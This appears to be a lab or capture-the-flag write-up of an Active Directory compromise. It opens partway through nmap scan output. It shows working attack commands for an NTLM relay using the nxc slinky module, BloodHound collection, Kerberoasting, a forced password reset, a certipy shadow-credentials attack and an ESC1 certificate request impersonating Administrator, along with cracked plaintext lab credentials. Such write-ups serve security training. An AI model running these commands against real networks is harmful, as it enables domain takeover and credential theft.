| qBHxzKJsRFH6na016vkfwmmx3/klu/31UTzo0rG30uOyXzd3YrxFuzC6YMzXHnBx
| DZpc1BJjz2Y26r1jA5xeja8cN3gzq368ywBUds2AFOf664AMRCPi0aUZOttlykhm
| Mq13e/xOQq74aJPHtky4e60fafgVN7Efr3JvUzyq8o00ks61PzBpBeOE10yMp0fq
| RJ9VVjkyBD7cVKJ4evaEJ7OEDVFZjwvJ4qhFmlG3fwZlrNDURRrW5IFONAtgUmvj
| xZbQHvZzS3aq10XEZslNEjnniVbENg910ZqiuU920mbqKd9EbIaAJBrYKQIDAQAB
| oyQwIjATBgNVHSUEDDAKBggrBgEFBQcDATALBgNVHQ8EBAMCBDAwDQYJKoZIhvcN
| AQELBQADggEBAD3lCqIt0mJPDJdCIFDkedJYCG7jJy9uDKS3lUkAs4LkoMvD+JzQ
| HCikDcZryM+59VbtLtVjWFmgPv6ZnqvkdjIGcE2xiRl3HAIJM3TObGu491Y+UR0f
| 74sduW02wdkVzpABK2iRSFhSZvtnroI2iUnnV0p7JiDbj5pbO7ZiDXgfBXCK05Tz
| xev93Uesy5KJoVVkDoAZoeuF5yD7dAcb65b6dhHHBmf+Elt57yYaSnH3bVbYeFzI
| OCOy97Ou67xNsaeMzutXg7bmGjj4roglG5C7ajpB0e5nt40IkDjSIITbUVfOq8aY
| TWZUXHHcmh36PxSWRAA5wjAZlom2BYXdg1o=
|_-----END CERTIFICATE-----
5985/tcp  open  http          syn-ack ttl 127 Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
49668/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
49676/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :
SF-Port3389-TCP:V=7.99%I=7%D=12/11%Time=6B1C4ED7%P=x86_64-pc-linux-gnu%r(T
SF:erminalServerCookie,13,"\x03\0\0\x13\x0e\xd0\0\0\x124\0\x02\?\x08\0\x02
SF:\0\0\0");
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| nbstat: NetBIOS name: WS-IT, NetBIOS user: <unknown>, NetBIOS MAC: 0a:ff:d4:e2:58:d3 (unknown)
| Names:
|   WS-IT<00>            Flags: <unique><active>
|   ORION<00>            Flags: <group><active>
|   WS-IT<20>            Flags: <unique><active>
| Statistics:
|   0a ff d4 e2 58 d3 00 00 00 00 00 00 00 00 00 00 00
|   00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00
|_  00 00 00 00 00 00 00 00 00 00 00 00 00 00
|_clock-skew: mean: 0s, deviation: 0s, median: -1s
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled and required
| smb2-time: 
|   date: 2026-12-11T19:29:10
|_  start_date: N/A
| p2p-conficker: 
|   Checking for Conficker.C or higher...
|   Check 1 (port 11095/tcp): CLEAN (Timeout)
|   Check 2 (port 46690/tcp): CLEAN (Timeout)
|   Check 3 (port 46110/udp): CLEAN (Timeout)
|   Check 4 (port 40202/udp): CLEAN (Timeout)
|_  0/4 checks are positive: Host is CLEAN or ports are blocked

Read data files from: /usr/share/nmap
Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Fri Dec 11 14:29:52 2026 -- 1 IP address (1 host up) scanned in 102.65 seconds
```

### SMB Enumeration (IT Workstation)

![alt text](image.png)

![alt text](image-1.png)

#### NTLM Relay Attack (IT Workstation)

```jsx
nxc smb 10.0.0.6 -u 'Guest' -p '' -M slinky -o SERVER=192.168.211.2 NAME=hello
```

![alt text](image-2.png)

![alt text](image-3.png)

#### Cracking the Hash

![alt text](image-4.png)

Updated Credentials `b.williams:williams123`.

Now Lets see what `b.williams` have access to.

![alt text](image-5.png)

![alt text](image-6.png)

![alt text](image-7.png)

Downloading all the pdf files, but nothing suspicious found here. Also tried to upload the files but failed to upload. 

![alt text](image-8.png)

No Winrm Access available here.

![alt text](image-9.png)

# Dead End

For me here it was a dead end, but the nxc scan on DC let’s me find b.williams access.

![alt text](image-10.png)

## Bloodhound Exfiltration

Exfiltrate the DC data via bloodhound-python.

```jsx
bloodhound-python -u 'b.williams' -p 'williams123' -d 'orion.local' -ns 10.0.0.5 -c ALL --zip --dns-tcp
```

![alt text](image-11.png)

![alt text](image-12.png)

Nothing serious found let’s exfiltrate all the users in DC via nxc.

![alt text](image-13.png)

Now trying ASRepRoasting and Kerberoasting

### AsRep Roasting Failed

![alt text](image-14.png)

### Kerberoasting - Success

![alt text](image-15.png)

#### Cracking Kerberos Ticket

![alt text](image-16.png)

![alt text](image-17.png)

updated credentials = `svc-onboarding:password2510` 

Let’s enumerate Bloodhound.

Svc-onboarding has force password change over the following users:

`d.brooks` , `s.mitchell` , `j.carter` .

![alt text](image-18.png)

Let’s enumerate all and analyze which user will give us better access.

![alt text](image-19.png)

![alt text](image-20.png)

Ok we are going with s.mitchell user.

![alt text](image-21.png)

### Password Change

![alt text](image-22.png)

```jsx
net rpc password "s.mitchell" "newP@ssword2022" -U "orion.local"/"svc-onboarding"%"password2510" -S "DC01.orion.local"
```

![alt text](image-23.png)

We will go with m.white user.

![alt text](image-24.png)

![alt text](image-25.png)

Ok, let me get this straight so `m.white`  is a member of WS-IT Remote Access (Winrm). So hypothetically if we change the password we will have winrm access of Workstation IT.

Time for Targetted kerberoasting.

![alt text](image-26.png)

TargettedKerberoasting Failed

![alt text](image-27.png)

Let’s try different approach because auth is very strong let’s perform certificate attacks. It is not a hunch in the bloodhound there is a mention of shadow credentials attack via certipy-ad.

```jsx
certipy-ad shadow auto \ 
  -u 's.mitchell@orion.local' \
  -p 'newP@ssword2022' \
  -account m.white \ 
  -dc-ip 10.0.0.5
```

![alt text](image-28.png)

Just as i imagined we were told to go DC and perform certain attacks just to take Workstation access.

![alt text](image-29.png)

## Shell as M.White (It Workstation)

![alt text](image-30.png)

![alt text](image-31.png)

# Privilege Escalation to access DC

In the history file while logged in as m.white in workstation. we found m.reeves creentials.

![alt text](image-32.png)

Damn! we got something big.

![alt text](image-33.png)

Let’s try to take 

![alt text](image-34.png)

![alt text](image-35.png)

![alt text](image-36.png)

![alt text](image-37.png)

Meaning 

![alt text](image-38.png)

Because WinRm took too much time to download, lets trying download it via smbclient.

![alt text](image-39.png)

![alt text](image-40.png)

Found Nothing so trying to search a different Share, because i was unable to find anything.

![alt text](image-41.png)

Found svc-pki credentials `Pki@Orion2026!` .

![alt text](image-42.png)

![alt text](image-43.png)

![alt text](image-44.png)

Startiing Certificate Attacks. ESC 1 vulnerable

![alt text](image-45.png)

![alt text](image-46.png)

```jsx
certipy-ad req -u 'svc-pki@orion.local' -p 'Pki@Orion2026!' -dc-ip 10.0.0.5 -ca orion-DC01-CA -target 'dc01.orion.local' -template 'OrionAuth' -upn 'Administrator@orion.local' -debug
```

![alt text](image-47.png)

![alt text](image-48.png)

![alt text](image-49.png)

![alt text](image-50.png)